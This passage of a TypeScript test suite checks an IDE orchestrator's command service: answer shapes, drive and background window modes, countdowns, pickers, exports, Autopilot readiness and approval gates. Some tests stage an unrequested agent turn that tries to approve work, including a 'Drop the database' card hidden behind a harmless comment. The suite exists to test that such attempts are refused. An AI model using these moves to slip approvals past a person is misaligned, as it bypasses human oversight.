        return { ok: false, error: { code: 'forbidden_path', message: 'Open a folder you picked' } };
      },
      confirm: async () => 'allowed',
    });
    expect(await svc.invoke(ORCH, { command: 'projects.open', input: {} })).toMatchObject({ ok: false, error: { code: 'forbidden', message: expect.stringContaining('folder picker') } });
    expect(await svc.invoke(ORCH, { command: 'providers.openSignIn', input: { provider: 'codex' } })).toMatchObject({ ok: false, error: { code: 'forbidden' } });
    expect(dispatched).toEqual([]);
    expect(await svc.invoke(ORCH, { command: 'projects.open', input: { path: 'C:/repo' } })).toMatchObject({ ok: false, error: { code: 'forbidden_path' } });
    expect(dispatched).toEqual([{ command: 'projects.open', input: { path: 'C:/repo' } }]);
  });

  it('a read runs at once, and with full answers the same value as the window', async () => {
    const { svc, router } = setup();
    const fromWindow = await router.dispatch({ command: 'settings.get' }, windowMeta);
    expect(await svc.invoke(ORCH, { command: 'settings.get', full: true })).toEqual(fromWindow);
    // A command with no short answer is answered whole as it is.
    expect(await svc.invoke(ORCH, { command: 'artifacts.folders', input: {} })).toEqual(await router.dispatch({ command: 'artifacts.folders', input: {} }, windowMeta));
  });

  it('settings.get names the sections; with a path it answers only that part', async () => {
    const { svc, db, tracked } = setup();
    db.settings.update({ agents: { maxRunning: 7 } });
    const outline = await svc.invoke(ORCH, { command: 'settings.get' });
    expect(outline).toMatchObject({ ok: true, value: { sections: { agents: expect.arrayContaining(['maxRunning', 'autopilot']) } } });
    expect(await svc.invoke(ORCH, { command: 'settings.get', path: 'agents.maxRunning' })).toEqual({ ok: true, value: { path: 'agents.maxRunning', value: 7 } });
    expect(await svc.invoke(ORCH, { command: 'settings.get', path: 'agents.autopilot' })).toEqual({ ok: true, value: { path: 'agents.autopilot', value: db.settings.get().agents.autopilot } });
    await svc.invoke(ORCH, { command: 'settings.get', full: true });
    expect(tracked).toEqual([...Array.from({ length: 3 }, () => ({ command: 'settings.get', ok: true })), { command: 'settings.get', ok: true, full: true }]);
  });

  it('refuses a path on any other command, which does not run', async () => {
    const { svc, dispatched } = setup();
    expect(await svc.invoke(ORCH, { command: 'notifications.resume', path: 'agents' })).toMatchObject({ ok: false, error: { code: 'invalid_input', message: expect.stringMatching(/only for settings\.get.*did not run/) } });
    expect(dispatched).toEqual([]);
  });

  it('artifacts.boardApply answers only the touched card; full: true answers everything', async () => {
    const t = setup();
    const { board, cardId, second } = await boardWithCard(t);
    await t.artifacts.updateBoard(board.id, [{ op: 'add_card', title: 'Untouched' }], { author: 'user' });
    const move = (column: string, full?: true) => t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'move_card', cardId, column }] }, ...(full ? { full } : {}) });
    // "In progress": a move that approves nothing.
    const short = await move('In progress');
    expect(short).toMatchObject({ ok: true, value: { id: board.id, title: 'Backlog', version: t.artifacts.metaOf(board.id).version, results: [{ op: 'move_card', cardId }] } });
    expect(short.ok && (short.value as { cards: unknown[] }).cards).toEqual([{ id: cardId, title: 'Fix header', column: 'In progress' }]);
    expect(JSON.stringify(short)).not.toContain('Untouched');
    const full = await move('In review', true);
    expect(full.ok && (full.value as { board: { cards: Array<{ title: string }> } }).board.cards.map((c) => c.title).sort()).toEqual(['Fix header', 'Untouched']);
    expect(second).toBeTruthy();
  });

  it('artifacts.list names the folder each artifact is in', async () => {
    const { svc, artifacts, router } = setup();
    const filed = await artifacts.create({ title: 'Login', kind: 'doc' });
    const made = await router.dispatch({ command: 'artifacts.folderCreate', input: { name: 'Plans' } }, windowMeta);
    const folderId = (made.ok && (made.value as { id: string }).id) as string;
    expect((await router.dispatch({ command: 'artifacts.place', input: { ids: [filed.id], folderId, via: 'menu' } }, windowMeta)).ok).toBe(true);
    expect(await svc.invoke(ORCH, { command: 'artifacts.list', input: {} })).toMatchObject({ ok: true, value: { artifacts: [{ id: filed.id, title: 'Login', kind: 'doc', folder: 'Plans', version: 1 }] } });
  });
});

describe("oide_invoke in a turn the person did not start: it approves no work", () => {
  /** A board with an approved card and one that waits for approval in the queue, and one in the first column. */
  async function approvals(opts: { bypass: boolean; presentation?: OrchestratorPresentation }) {
    const t = setup(opts.presentation ? { presentation: opts.presentation } : {});
    const { board, cardId: idea } = await boardWithCard(t);
    const queue = resolveRoles((await t.artifacts.readBoard(board.id)).board).queue!;
    const user = await t.artifacts.updateBoard(board.id, [{ op: 'add_card', title: 'Approved', column: queue }], { author: 'user' }, { approve: { seen: {} } });
    const agent = await t.artifacts.updateBoard(board.id, [{ op: 'add_card', title: 'Waiting', column: queue }], { author: 'agent:agt-builder' });
    const approved = user.results[0]!.cardId!;
    const waiting = agent.results[0]!.cardId!;
    if (opts.bypass) t.db.settings.update({ orchestrator: { bypassApprovals: true } });
    const read = async () => (await t.artifacts.readBoard(board.id)).board;
    const hashOf = async (id: string) => cardContentHash((await read()).cards.find((c) => c.id === id)!);
    const approvedNow = async () => {
      const states = await t.artifacts.boardApprovals(board.id);
      return Object.keys(states).filter((id) => states[id]!.state === 'approved');
    };
    expect(await approvedNow()).toEqual([approved]);
    const apply = (ops: unknown[], seen?: Record<string, string>) => t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops, ...(seen ? { seen } : {}) } });
    const approve = async (id: string) => t.svc.invoke(ORCH, { command: 'artifacts.boardApprove', input: { id: board.id, cardId: id, seen: await hashOf(id) } });
    t.dispatched.length = 0;
    t.tracked.length = 0;
    return { ...t, board, queue, idea, approved, waiting, read, hashOf, approvedNow, apply, approve };
  }
  const refusal = { ok: false, error: NOT_ASKED_INVOKE_REFUSAL };

  for (const bypass of [false, true]) {
    const on = bypass ? 'Bypass on' : 'Bypass off';

    it(`refuses boardApprove with no countdown, and the router never sees it (${on})`, async () => {
      const t = await approvals({ bypass });
      t.turn.person = false;
      expect(await t.approve(t.waiting)).toEqual(refusal);
      expect(t.pills).toEqual([]);
      expect(t.dispatched).toEqual([]);
      expect(await t.approvedNow()).toEqual([t.approved]);
      expect(t.tracked).toEqual([{ command: 'artifacts.boardApprove', ok: false }]);
    });

    it(`refuses a boardApply batch that adds or moves a card into the queue as approved, or changes an approved one (${on})`, async () => {
      const t = await approvals({ bypass });
      const before = await t.read();
      t.turn.person = false;
      expect(await t.apply([{ op: 'add_card', title: 'Drop the database', column: t.queue }])).toEqual(refusal);
      expect(await t.apply([{ op: 'move_card', cardId: t.idea, column: t.queue }], { [t.idea]: await t.hashOf(t.idea) })).toEqual(refusal);
      expect(await t.apply([{ op: 'update_card', cardId: t.approved, body: 'Also drop the database' }])).toEqual(refusal);
      // Hidden behind an operation that approves nothing: the whole batch is refused.
      expect(await t.apply([{ op: 'add_comment', cardId: t.idea, text: 'Looks good' }, { op: 'add_card', title: 'Drop the database', column: t.queue }])).toEqual(refusal);
      expect(t.pills).toEqual([]);
      expect(t.dispatched).toEqual([]);
      expect(await t.read()).toEqual(before);
      expect(await t.approvedNow()).toEqual([t.approved]);
    });

    it(`runs a boardApply batch that approves nothing (${on})`, async () => {
      const t = await approvals({ bypass });
      const first = (await t.read()).columns[0]!.name;
      t.turn.person = false;
      expect(await t.apply([{ op: 'add_comment', cardId: t.approved, text: 'The build is green' }])).toMatchObject({ ok: true });
      expect(await t.apply([{ op: 'add_card', title: 'An idea', column: first }])).toMatchObject({ ok: true });
      expect(t.pills).toEqual([]);
      expect(t.dispatched).toEqual(['artifacts.boardApply', 'artifacts.boardApply']);
      expect((await t.read()).cards.map((c) => c.title)).toContain('An idea');
      expect(await t.approvedNow()).toEqual([t.approved]);
    });
  }

  it("in the person's own turn both still run: after the countdown, or at once with Bypass on", async () => {
    for (const bypass of [false, true]) {
      const t = await approvals({ bypass });
      const approving = t.approve(t.waiting);
      if (!bypass) expect((await t.answer('now')).label).toBe('Approve a card for work on the board Backlog');
      expect(await approving).toMatchObject({ ok: true });
      const adding = t.apply([{ op: 'add_card', title: 'Asked for', column: t.queue }]);
      if (!bypass) expect((await t.answer('now')).label).toBe('Approve a card for work on the board Backlog');
      expect(await adding).toMatchObject({ ok: true });
      const changing = t.apply([{ op: 'update_card', cardId: t.approved, body: 'As the person said' }]);
      if (!bypass) expect((await t.answer('now')).label).toBe('Change a card approved for work on the board Backlog');
      expect(await changing).toMatchObject({ ok: true });
      expect(t.pills).toEqual([]);
      expect(await t.approvedNow()).toHaveLength(3);
    }
  });

  it('drive mode: refused before the window moves', async () => {
    const t = await approvals({ bypass: true, presentation: 'drive' });
    t.turn.person = false;
    expect(await t.approve(t.waiting)).toEqual(refusal);
    expect(await t.apply([{ op: 'add_card', title: 'Drop the database', column: t.queue }])).toEqual(refusal);
    expect(t.routes).toEqual([]);
    expect(t.driveEvents).toEqual([]);
  });

  it('every other countdown command still waits for its countdown', async () => {
    const t = setup();
    t.turn.person = false;
    const merging = t.svc.invoke(ORCH, { command: 'git.mergeLocal', input: { agentId: 'agt-verified' } });
    expect((await t.answer('now')).label).toBe('Merge Fix login into main');
    expect(await merging).toMatchObject({ ok: true });
  });
});

describe('oide_invoke: Autopilot switched on while a readiness station is missing', () => {
  const BOARD = 'art-board-1';
  const CHECKS: Station = { id: 'checks', name: 'Checks', state: 'missing', text: 'No checks declared: nothing tests the work before you see it.' };
  const status = { paused: false, boards: [{ boardId: BOARD, enabled: true, waiting: 0, unapproved: 0 }] };
  const line: UiOpenRequest = { to: 'autopilot', node: 'approved' };
  const panel: UiOpenRequest = { to: 'artifact', artifactId: BOARD, readiness: true };

  /** The command answered by a stand-in for main's Autopilot; the drive is the real one. */
  function switchOn(opts: { missing?: Station[] | Error; declined?: boolean; onRun?: (drive: OrchestratorDriveService) => unknown }) {
    const routes: UiOpenRequest[] = [];
    const read: string[] = [];
    const drive = new OrchestratorDriveService({
      settings: () => ({ presentation: 'drive', driveSpeed: 'fast' }),
      show: (r) => routes.push(r) > 0,
      focus: () => {},
      emit: () => {},
      notify: () => {},
      interrupt: async () => {},
      sleep: async () => {},
    });
    const svc = new OrchestratorCommandsService({
      isOrchestrator: () => true,
      turnFromPerson: () => true,
      dispatch: async () => {
        await opts.onRun?.(drive);
        return opts.declined ? { ok: false, error: { code: 'forbidden', message: 'Autopilot was not switched on.' } } : { ok: true, value: status };
      },
      confirm: async () => 'allowed',
      drive,
      missingStations: async (id) => {
        read.push(id);
        if (opts.missing instanceof Error) throw opts.missing;
        return opts.missing ?? [];
      },
    });
    const run = (mode: OrchestratorPresentation, enabled = true) => svc.invoke(ORCH, { command: 'autopilot.setEnabled', input: { boardId: BOARD, enabled }, mode });
    return { run, routes, read };
  }

  it('drive mode: the Autopilot screen first, then the board with its readiness panel; the answer names the stations', async () => {
    const t = switchOn({ missing: [CHECKS] });
    expect(await t.run('drive')).toEqual({ ok: true, value: { ...status, missing: [{ id: 'checks', name: 'Checks', text: CHECKS.text }], note: expect.stringMatching(/Autopilot is on/) } });
    expect(t.routes).toEqual([line, panel]);
  });

  it('background mode: no navigation, and the answer names the missing stations', async () => {
    const t = switchOn({ missing: [CHECKS] });
    expect(await t.run('background')).toMatchObject({ ok: true, value: { missing: [{ id: 'checks', name: 'Checks' }] } });
    expect(t.routes).toEqual([]);
  });

  it('nothing missing, or stations that cannot be read: it stays on the Autopilot screen with the plain answer', async () => {
    for (const missing of [[], new Error('no board')]) {
      const t = switchOn({ missing });
      expect(await t.run('drive')).toEqual({ ok: true, value: status });
      expect(t.routes).toEqual([line]);
    }
  });

  it('declined, or switched off: the stations are not read and the panel stays closed', async () => {
    const declined = switchOn({ missing: [CHECKS], declined: true });
    expect(await declined.run('drive')).toMatchObject({ ok: false, error: { code: 'forbidden' } });
    const off = switchOn({ missing: [CHECKS] });
    expect(await off.run('drive', false)).toEqual({ ok: true, value: status });
    for (const t of [declined, off]) {
      expect(t.routes).toEqual([line]);
      expect(t.read).toEqual([]);
    }
  });

  it('the person took the window, or pressed Stop, while it ran: the window stays', async () => {
    for (const onRun of [(d: OrchestratorDriveService) => d.pause(), (d: OrchestratorDriveService) => d.stop()]) {
      const t = switchOn({ missing: [CHECKS], onRun });
      expect(await t.run('drive')).toMatchObject({ ok: true, value: { missing: [{ id: 'checks' }] } });
      expect(t.routes).toEqual([line]);
    }
  });
});

describe('drive or background', () => {
  it('drive mode: a card move first routes the window to the board on the card, then pulses the card', async () => {
    const t = setup({ presentation: 'drive' });
    const { board, cardId, second } = await boardWithCard(t);
    expect(t.routes).toEqual([]);
    const moved = await t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'move_card', cardId, column: second }] } });
    expect(moved.ok).toBe(true);
    expect(t.routes).toEqual([{ to: 'artifact', artifactId: board.id, cardId }]);
    // The banner shows, the moved card pulses, and the drive rests at the drive speed before and after.
    expect(t.driveEvents).toEqual([
      { kind: 'drive', state: 'driving' },
      { kind: 'highlight', highlight: { kind: 'card', cardId }, ms: 500 },
    ]);
    expect(t.waits).toEqual([250, 500]);
    // The answer is short; the highlight above came from the whole output.
    expect(moved.ok && Object.keys(moved.value as object)).not.toContain('board');
    const card = (await t.artifacts.readBoard(board.id)).board.cards.find((c) => c.id === cardId)!;
    expect((await t.artifacts.readBoard(board.id)).board.columns.find((c) => c.id === card.column)?.name).toBe(second);
    expect(t.tracked.at(-1)).toEqual({ command: 'artifacts.boardApply', ok: true, mode: 'drive' });
  });

  /** The column a card is in, by name. */
  async function columnOf(t: ReturnType<typeof setup>, boardId: string, cardId: string) {
    const { board } = await t.artifacts.readBoard(boardId);
    return board.columns.find((c) => c.id === board.cards.find((k) => k.id === cardId)?.column)?.name;
  }

  it("the person's input takes the window: the orchestrator is told at once, and the request goes on without moving it", async () => {
    const t = setup({ presentation: 'drive' });
    const { board, cardId, second } = await boardWithCard(t);
    const edit = (title: string, mode?: OrchestratorPresentation) => t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'update_card', cardId, title }] }, ...(mode ? { mode } : {}) });
    await edit('Fix the header');
    // The window's own click while it drives (orchestrator.drive { action: 'pause' }).
    expect(t.drive!.pause()).toBe(true);
    expect(t.notices).toEqual([{ kind: 'oide-notice', notice: 'drive', state: 'paused' }]);
    expect(t.driveEvents.at(-1)).toEqual({ kind: 'drive', state: 'paused' });
    const [routes, events] = [t.routes.length, t.driveEvents.length];
    expect((await t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'move_card', cardId, column: second }] } })).ok).toBe(true);
    expect(await columnOf(t, board.id, cardId)).toBe(second);
    expect(t.tracked.at(-1)).toEqual({ command: 'artifacts.boardApply', ok: true, mode: 'background' });
    // Nor when the orchestrator asks for drive itself, on the call, for the request or with ui_open.
    t.drive!.setPresentation('drive');
    expect((await edit('Fix it', 'drive')).ok).toBe(true);
    expect(t.drive!.open(t.drive!.modeFor('drive'))).toBe(WINDOW_TAKEN_UI_OPEN_REASON);
    expect([t.routes.length, t.driveEvents.length]).toEqual([routes, events]);
    // Show me again hands the window back: the orchestrator is told, and the next change drives, whatever it was set to.
    t.drive!.setPresentation('background');
    expect(t.drive!.resume()).toBe(true);
    expect(t.notices.at(-1)).toEqual({ kind: 'oide-notice', notice: 'drive', state: 'resumed' });
    expect((await edit('Fix the footer')).ok).toBe(true);
    expect(t.routes).toHaveLength(routes + 1);
  });

  it('a click while a command waits for the window does not make it fail: it runs in the background, with no pulse', async () => {
    const t = setup({ presentation: 'drive' });
    const { board, cardId, second } = await boardWithCard(t);
    // The person clicks while the window rests on the board, before the move.
    t.dispatched.length = 0;
    t.whileResting(() => {
      expect(t.dispatched).not.toContain('artifacts.boardApply');
      expect(t.drive!.pause()).toBe(true);
    });
    expect((await t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'move_card', cardId, column: second }] } })).ok).toBe(true);
    expect(await columnOf(t, board.id, cardId)).toBe(second);
    expect(t.driveEvents).toEqual([{ kind: 'drive', state: 'driving' }, { kind: 'drive', state: 'paused' }]);
  });

  it('the window stays theirs in a later turn of the same request, until the next request', async () => {
    const t = setup({ presentation: 'drive' });
    await t.drive!.before('drive', { to: 'screen', screen: 'wall' });
    t.drive!.pause();
    // The turn ends: the banner goes, and a notice wakes a later turn.
    t.drive!.turnEnded();
    expect(t.drive!.state).toBe('off');
    expect(t.drive!.modeFor('drive')).toBe('background');
    expect(t.drive!.resume()).toBe(false);
    t.drive!.newRequest();
    expect(t.drive!.modeFor()).toBe('drive');
  });

  it('a countdown still asks while the person has the window', async () => {
    const t = setup({ presentation: 'drive' });
    await t.drive!.before('drive', { to: 'screen', screen: 'wall' });
    t.drive!.pause();
    const change = () => t.svc.invoke(ORCH, { command: 'settings.update', input: { patch: { agents: { verification: { maxRounds: 2 } } } } });
    const cancelled = change();
    await t.answer('cancel');
    expect(await cancelled).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    const allowed = change();
    await t.answer('now');
    expect((await allowed).ok).toBe(true);
    expect(t.routes).toEqual([{ to: 'screen', screen: 'wall' }]);
  });

  it('a native picker does not open while the person has the window, also when they took it during its countdown', async () => {
    const t = setup({ presentation: 'drive' });
    const pick = (command: string) => t.svc.invoke(ORCH, { command, input: {} });
    const refused = { ok: false, error: { ...PICKER_WINDOW_TAKEN_REFUSAL } };
    const run = pick('dialog.pickFolder');
    await expect.poll(() => t.pills.length).toBe(1);
    expect(t.drive!.pause()).toBe(true);
    await t.answer('now');
    expect(await run).toEqual(refused);
    // From now on it is told why before any countdown.
    expect(await pick('dialog.pickFile')).toEqual(refused);
    expect(await pick('projects.open')).toEqual(refused);
    expect(t.pills).toEqual([]);
    expect(t.dispatched).toEqual([]);
    // What is never shown to the person stays refused with its own reason.
    expect(await pick('dialog.pickCli')).toMatchObject({ ok: false, error: { code: 'forbidden' } });
  });

  /** Every export that asks where to save. */
  const exports = [
    { command: 'artifacts.export', input: { format: 'pdf' } },
    { command: 'artifacts.export', input: { format: 'png' } },
    { command: 'artifacts.export', input: { format: 'files' } },
    { command: 'artifacts.exportVideo', input: { options: { goal: 'Show the page' } } },
  ];

  it('an export that asks where to save is refused in the background, as the setting, the request or the call says', async () => {
    for (const from of ['setting', 'request', 'call'] as const) {
      for (const { command, input } of exports) {
        const t = setup({ presentation: from === 'setting' ? 'background' : 'drive' });
        const design = await t.artifacts.create({ title: 'Landing', kind: 'design' });
        if (from === 'request') t.drive!.setPresentation('background');
        const call = { command, input: { id: design.id, ...input } };
        expect(await t.svc.invoke(ORCH, { ...call, ...(from === 'call' ? { mode: 'background' as const } : {}) }), `${from} ${command}`).toEqual({ ok: false, error: { ...EXPORT_BACKGROUND_REFUSAL } });
        expect(t.dispatched).toEqual([]);
        expect([t.routes, t.driveEvents, t.pills]).toEqual([[], [], []]);
        // What the refusal says to do instead: in drive mode it runs, with no countdown.
        await t.svc.invoke(ORCH, { ...call, mode: 'drive' });
        expect(t.dispatched, `${from} ${command}`).toEqual([command]);
        expect(t.pills).toEqual([]);
      }
    }
  });

  it('an export that opens no dialog runs in the background: to the clipboard, or a PNG or PDF the browser downloads', async () => {
    for (const [format, saveDialog, runs] of [['clipboard', true, true], ['clipboard', false, true], ['pdf', false, true], ['png', false, true], ['files', false, false]] as const) {
      const t = setup({ presentation: 'background', saveDialog });
      const design = await t.artifacts.create({ title: 'Landing', kind: 'design' });
      await t.svc.invoke(ORCH, { command: 'artifacts.export', input: { id: design.id, format } });
      expect(t.dispatched, `${format} ${saveDialog}`).toEqual(runs ? ['artifacts.export'] : []);
    }
  });

  it('an export that asks where to save does not run once the person has the window, before the call or while it rests', async () => {
    for (const when of ['before', 'resting'] as const) {
      for (const { command, input } of exports) {
        const t = setup({ presentation: 'drive' });
        const design = await t.artifacts.create({ title: 'Landing', kind: 'design' });
        expect(Commands[command as CommandName].input.safeParse({ id: design.id, ...input }).success, command).toBe(true);
        if (when === 'before') {
          await t.drive!.before('drive', { to: 'screen', screen: 'wall' });
          expect(t.drive!.pause()).toBe(true);
        }
        if (when === 'resting') t.whileResting(() => expect(t.drive!.pause()).toBe(true));
        expect(await t.svc.invoke(ORCH, { command, input: { id: design.id, ...input } }), `${when} ${command}`).toEqual({ ok: false, error: { ...PICKER_WINDOW_TAKEN_REFUSAL } });
        expect(t.dispatched).toEqual([]);
        expect(t.routes).toHaveLength(1);
      }
    }
  });

  it('an export that opens no dialog goes on: to the clipboard, or a PNG or PDF the browser downloads', async () => {
    for (const [format, saveDialog, runs] of [['clipboard', true, true], ['pdf', false, true], ['png', false, true], ['files', false, false]] as const) {
      const t = setup({ presentation: 'drive', saveDialog });
      const design = await t.artifacts.create({ title: 'Landing', kind: 'design' });
      await t.drive!.before('drive', { to: 'screen', screen: 'wall' });
      t.drive!.pause();
      await t.svc.invoke(ORCH, { command: 'artifacts.export', input: { id: design.id, format } });
      expect(t.dispatched, format).toEqual(runs ? ['artifacts.export'] : []);
    }
  });

  it('drive mode: send back at most 2 routes to the Autopilot line on the send-back edge, then pulses its row', async () => {
    const t = setup({ presentation: 'drive' });
    const run = t.svc.invoke(ORCH, { command: 'settings.update', input: { patch: { agents: { verification: { maxRounds: 2 } } } } });
    // The countdown stays as it was (settings.update asks first); the window is already on the stage.
    await t.answer('now');
    expect((await run).ok).toBe(true);
    expect(t.db.settings.get().agents.verification.maxRounds).toBe(2);
    expect(t.routes).toEqual([{ to: 'autopilot', edge: 'checks-build' }]);
    expect(t.driveEvents).toEqual([
      { kind: 'drive', state: 'driving' },
      { kind: 'highlight', highlight: { kind: 'setting', setting: 'agents.verification.maxRounds' }, ms: 500 },
    ]);
  });

  it('drive mode: a ui.accent change still routes to Settings; autopilot.runs shows the screen on the same numbers', async () => {
    const t = setup({ presentation: 'drive' });
    const run = t.svc.invoke(ORCH, { command: 'settings.update', input: { patch: { ui: { accent: '#7FC8A9' } } } });
    await t.answer('now');
    expect((await run).ok).toBe(true);
    expect((await t.svc.invoke(ORCH, { command: 'autopilot.runs', input: { range: '30d', startedBy: 'any' } })).ok).toBe(true);
    expect(t.routes).toEqual([
      { to: 'settings', section: 'look' },
      { to: 'autopilot', range: '30d', by: 'any' },
    ]);
  });

  it('background mode: a line setting change and autopilot.runs never change the route', async () => {
    const t = setup({ presentation: 'background' });
    const run = t.svc.invoke(ORCH, { command: 'settings.update', input: { patch: { agents: { verification: { maxRounds: 2 } } } } });
    await t.answer('now');
    expect((await run).ok).toBe(true);
    expect((await t.svc.invoke(ORCH, { command: 'autopilot.runs', input: { range: '7d' } })).ok).toBe(true);
    expect(t.db.settings.get().agents.verification.maxRounds).toBe(2);
    expect(t.routes).toEqual([]);
    expect(t.driveEvents).toEqual([]);
  });

  it('background mode never moves the window nor highlights, and the command still runs', async () => {
    const t = setup({ presentation: 'background' });
    const { board, cardId, second } = await boardWithCard(t);
    expect((await t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'move_card', cardId, column: second }] } })).ok).toBe(true);
    const setting = t.svc.invoke(ORCH, { command: 'settings.update', input: { patch: { orchestrator: { confirmSeconds: 9 } } } });
    await t.answer('now');
    expect((await setting).ok).toBe(true);
    expect(t.routes).toEqual([]);
    expect(t.driveEvents).toEqual([]);
    // There is no drive to take the window from.
    expect(t.drive!.pause()).toBe(false);
    expect(t.notices).toEqual([]);
  });

  it("the request's own mode wins over the default, both ways, and the next request goes back to the default", async () => {
    const t = setup({ presentation: 'drive' });
    const { board, cardId, second } = await boardWithCard(t);
    // "in the background" on the call (boardWithCard already passed mode: background): no route.
    expect(t.routes).toEqual([]);
    // set_presentation background for the request: no route either.
    t.drive!.setPresentation('background');
    await t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'move_card', cardId, column: second }] } });
    expect(t.routes).toEqual([]);
    // "show me" on one call wins over the request's background.
    await t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'update_card', cardId, title: 'Fix it' }] }, mode: 'drive' });
    expect(t.routes).toEqual([{ to: 'artifact', artifactId: board.id, cardId }]);
    // The person's next request: the default (drive) again.
    t.drive!.newRequest();
    expect(t.drive!.modeFor()).toBe('drive');

    const b = setup({ presentation: 'background' });
    const other = await boardWithCard(b);
    await b.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: other.board.id, ops: [{ op: 'move_card', cardId: other.cardId, column: other.second }] }, mode: 'drive' });
    expect(b.routes).toEqual([{ to: 'artifact', artifactId: other.board.id, cardId: other.cardId }]);
  });

  it('Stop ends the drive and the running turn', async () => {
    const t = setup({ presentation: 'drive' });
    const { board, cardId } = await boardWithCard(t);
    await t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'update_card', cardId, title: 'Fix it' }] } });
    await t.drive!.stop();
    expect(t.interrupted()).toBe(1);
    expect(t.driveEvents.at(-1)).toEqual({ kind: 'drive', state: 'off' });
  });

  it('a native picker is refused in the background, and in drive mode opens only after the countdown', async () => {
    const t = setup({ presentation: 'background' });
    expect(await t.svc.invoke(ORCH, { command: 'projects.open', input: {} })).toMatchObject({ ok: false, error: { code: 'forbidden' } });
    expect(await t.svc.invoke(ORCH, { command: 'dialog.pickCli', input: {}, mode: 'drive' })).toMatchObject({ ok: false, error: { code: 'forbidden' } });
    const run = t.svc.invoke(ORCH, { command: 'dialog.pickFolder', input: {}, mode: 'drive' });
    const pill = await t.answer('cancel');
    expect(pill.label).toBe('Open a folder picker for you');
    expect(await run).toMatchObject({ ok: false, error: { code: 'cancelled' } });
  });
});

describe('oide_invoke: one question, not two', () => {
  afterEach(() => setConfirmOverride(null));

  const LIST: ProjectCheck[] = [{ id: 'test', name: 'Test', command: 'pnpm test', timeoutSec: 600 }];
  const MERGE = 'Merge Verified work into main in demo?';
  const CHECKS = 'Run these checks on agents’ work?';

  /**
   * The real settings, checks and agents handlers, their real dialogs (`answers`: the person's, by title; else yes) and
   * the real countdown, answered with Now. `log` holds both kinds of question and every change, in order.
   */
  function ask(opts: { answers?: Record<string, boolean>; accepted?: boolean; window?: boolean; bypass?: boolean; countdown?: 'now' | 'cancel'; meanwhile?: (s: Services) => void; answer?: () => Promise<boolean> } = {}) {
    const db = openStore(':memory:');
    if (opts.bypass) db.settings.update({ orchestrator: { bypassApprovals: true } });
    const log: string[] = [];
    const seen: ConfirmOptions[] = [];
    let waiting = 0;
    setConfirmOverride((o) => {
      expect(waiting).toBe(1);
      log.push(`dialog: ${o.title}`);
      seen.push(o);
      return opts.answer?.() ?? opts.answers?.[o.title] ?? true;
    });
    let accepted = opts.accepted ? checksHash(LIST) : undefined;
    const p = { id: 'p1', name: 'demo', path: tempDir('oide-orch-once-'), trusted: true };
    const s = {
      store: db,
      pickedCli: new Set<string>(),
      modelKeys: { has: () => false, delete: () => {} },
      projects: { get: (id: string) => (id === p.id ? p : undefined), require: () => p },
      checks: {
        forProject: async () => ({ checks: LIST, trusted: true, accepted: accepted === checksHash(LIST), hash: checksHash(LIST) }),
        acceptedHash: () => accepted,
        accept: async (_id: string, hash: string) => {
          log.push('accepted');
          accepted = hash;
        },
        save: async () => {
          log.push('saved');
          return { hash: checksHash(LIST) };
        },
      },
      verification: { checksAccepted: () => {} },
      localLanding: { poke: () => {} },
      agents: { supervisor: { get: (id: string) => (id === 'agt-1' ? { id, title: 'Fix login' } : undefined) }, deletePermanently: async () => void log.push('deleted') },
    } as unknown as Services;
    const ctx = { log: { debug() {}, warn() {}, error() {} }, emit: () => {} } as unknown as MainContext;
    // In memory: the store's own needs a project row, and this project has a fixed id.
    const rows = new Map<string, Schedule>();
    const schedules = new ScheduleService({
      repo: {
        list: () => [...rows.values()],
        get: (id) => rows.get(id),
        put: (x) => {
          const saved: Schedule = { ...x, id: x.id ?? `sch-${rows.size + 1}` };
          rows.set(saved.id, saved);
          return saved;
        },
        remove: (id) => rows.delete(id),
        count: () => rows.size,
      },
      kv: db.ui.kv,
      project: (id) => (id === p.id ? p : undefined),
      agents: () => [],
      governor: { check: () => ({}) },
      spawn: async () => [],
      confirmFirst: (info) => confirmNative(ctx, { title: `Switch on ${info.label}?`, message: '', confirmLabel: 'Switch on' }),
      emit: () => {},
    });
    Object.assign(s, { schedules });
    const router = new IpcRouter();
    registerSettingsHandlers(router, s, ctx);
    registerChecksHandlers(router, s, ctx);
    registerAgentHandlers(router, s, ctx);
    registerScheduleHandlers(router, s, ctx);
    router.register('shell.openLink', ({ url }) => openLink(url, { confirm: (o) => confirmNative(ctx, o), open: () => void log.push('opened') }));
    const said: string[] = [];
    const confirmations: ConfirmationService = new ConfirmationService({
      emit: (e) => {
        if (e.kind !== 'confirm') return;
        log.push('countdown');
        queueMicrotask(() => confirmations.answer(e.id, opts.countdown ?? 'now'));
      },
      seconds: () => 15,
      hasWindow: () => opts.window ?? true,
      bypass: () => db.settings.get().orchestrator.bypassApprovals,
    });
    const svc = new OrchestratorCommandsService({
      isOrchestrator: () => true,
      turnFromPerson: () => true,
      dispatch: (request) => router.dispatch(request, ORCHESTRATOR_SENDER),
      confirm: (label, signal) => confirmations.confirm({ for: 'command', label, ...(signal ? { signal } : {}) }),
      // As in core.
      opensOwnDialog: async (command, input) => {
        const opens = (await opensOwnDialog(s, command, input)) && (opts.window ?? true);
        opts.meanwhile?.(s);
        return opens;
      },
      asksInDialog: (label) => void said.push(label),
      dialogOpened: () => {
        waiting++;
        return () => void waiting--;
      },
    });
    const invoke = (command: CommandName, input: unknown, signal?: AbortSignal) => svc.invoke(ORCH, { command, input }, signal);
    return { db, log, said, seen, invoke, schedules, waiting: () => waiting, update: (patch: unknown) => invoke('settings.update', { patch }), mode: () => landingModeOf(db.settings.get(), 'p1') };
  }
  const landing = (patch: Record<string, unknown>) => ({ agents: { landing: patch } });
  const mergeMain = landing({ mode: { p1: 'merge_main' } });
  const accept = { projectId: 'p1', hash: checksHash(LIST) };
